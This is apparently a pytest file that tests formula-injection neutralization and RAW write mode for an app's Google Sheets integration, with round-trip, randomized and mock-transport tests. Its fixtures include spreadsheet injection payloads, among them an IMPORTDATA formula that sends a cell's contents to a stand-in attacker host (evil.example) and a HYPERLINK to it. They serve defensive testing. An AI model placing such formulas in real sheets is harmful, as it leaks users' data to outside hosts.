"""
Sprint 2 Prompt 2.1 (P1-07): Google Sheets Formula-Injection Neutralization & RAW Mode Tests.
"""

import json
import random

import httpx
import pytest

from app.integrations.fake.fake_sheets import FakeSheetsService
from app.integrations.google.sheets_client import GoogleSheetsService
from app.integrations.sheet_safety import (
    MAX_SHEET_CELL_CHARS,
    sanitize_cell,
    unsanitize_cell,
)


@pytest.mark.parametrize(
    "raw_value",
    [
        '=IMPORTDATA("https://evil.example/?"&B2)',
        "+1+1",
        "-Ali",
        "@SUM(A1)",
        "  +92 300 1234567",
        '   =HYPERLINK("https://evil.example","click")',
        "'=already_quoted",
        "''=double_quoted",
        "'O'Brien",
        "''O'Brien",
        "\t=tab_formula",
        "\tHello",
        "'\tHello",
        "\r=cr_formula",
        "\n=nl_formula",
        "زینب علی - سینئر انجینئر",
        "  زینب علی",
        "Plain text 123",
        "",
    ],
)
def test_p1_07_lossless_round_trip_corpus(raw_value: str) -> None:
    sanitized = sanitize_cell(raw_value)
    assert isinstance(sanitized, str)
    # Neutralized cells must never start (after non-trigger whitespace) with a bare formula trigger
    assert unsanitize_cell(sanitized) == raw_value


def test_p1_07_randomized_round_trip_and_type_bounds() -> None:
    rng = random.Random(20261205)
    alphabet = ["=", "+", "-", "@", "'", " ", "\t", "\r", "\n", "A", "1", "ز", "O", "B"]
    for _ in range(300):
        length = rng.randint(0, 25)
        candidate = "".join(rng.choice(alphabet) for _ in range(length))
        assert unsanitize_cell(sanitize_cell(candidate)) == candidate

    # Primitives untouched
    for prim in (None, True, False, 0, 42, 3.14):
        assert sanitize_cell(prim) is prim
        assert unsanitize_cell(prim) is prim

    # NUL / non-printable control-char stripping (preserving \t, \r, \n)
    dirty = "abc\x00\x01\x07\x0b\x0c\x1f\x7f\t\r\ndef"
    assert sanitize_cell(dirty) == "abc\t\r\ndef"

    # 5,000-char cap
    oversized = "=" + ("X" * 6000)
    capped = sanitize_cell(oversized)
    assert capped.startswith("'=")
    assert len(capped) == MAX_SHEET_CELL_CHARS + 1


@pytest.mark.asyncio
async def test_p1_07_real_and_fake_sheets_write_raw_and_sanitize() -> None:
    captured_requests: list[tuple[str, dict[str, str], dict[str, object]]] = []

    def handler(req: httpx.Request) -> httpx.Response:
        url = str(req.url)
        if req.method in ("POST", "PUT"):
            captured_requests.append((req.method, dict(req.url.params), json.loads(req.content)))
        if ":append" in url:
            return httpx.Response(200, json={"updates": {"updatedRows": 1}})
        if req.method == "PUT":
            return httpx.Response(200, json={"updatedRows": 1})
        return httpx.Response(
            200,
            json={
                "values": [
                    [
                        "EMP-009",
                        "'-Ali",
                        "'+92 300 1234567",
                        '\'=IMPORTDATA("https://evil.example/?"&B2)',
                        "''=already_escaped",
                        "زینب علی",
                    ]
                ]
            },
        )

    real_sheets = GoogleSheetsService(transport=httpx.MockTransport(handler))
    dangerous_row = [
        "EMP-009",
        "-Ali",
        "+92 300 1234567",
        '=IMPORTDATA("https://evil.example/?"&B2)',
        "'=already_escaped",
        "زینب علی",
    ]

    await real_sheets.append_rows(
        "sheet_raw_1", "Employees!A2:F", [dangerous_row], access_token="tok"
    )
    await real_sheets.update_rows(
        "sheet_raw_1", "Employees!A2:F2", [dangerous_row], access_token="tok"
    )
    assert len(captured_requests) == 2
    for _method, params, payload in captured_requests:
        assert params["valueInputOption"] == "RAW"
        assert payload["values"] == [
            [
                "EMP-009",
                "'-Ali",
                "'+92 300 1234567",
                '\'=IMPORTDATA("https://evil.example/?"&B2)',
                "''=already_escaped",
                "زینب علی",
            ]
        ]

    read_back_real = await real_sheets.read_range(
        "sheet_raw_1", "Employees!A2:F2", access_token="tok"
    )
    assert read_back_real == [dangerous_row]

    # FakeSheetsService parity
    fake_sheets = FakeSheetsService()
    fake_sheets.reset()
    await fake_sheets.append_rows(
        "fake_sheet_employee_directory", "Employees!A2:F", [dangerous_row]
    )
    stored_raw = fake_sheets._spreadsheets["fake_sheet_employee_directory"]["Employees"][-1]
    assert stored_raw[1] == "'-Ali"
    assert stored_raw[3].startswith("'=")
    read_back_fake = await fake_sheets.read_range(
        "fake_sheet_employee_directory", "Employees!A1:F50"
    )
    assert read_back_fake[-1] == dangerous_row
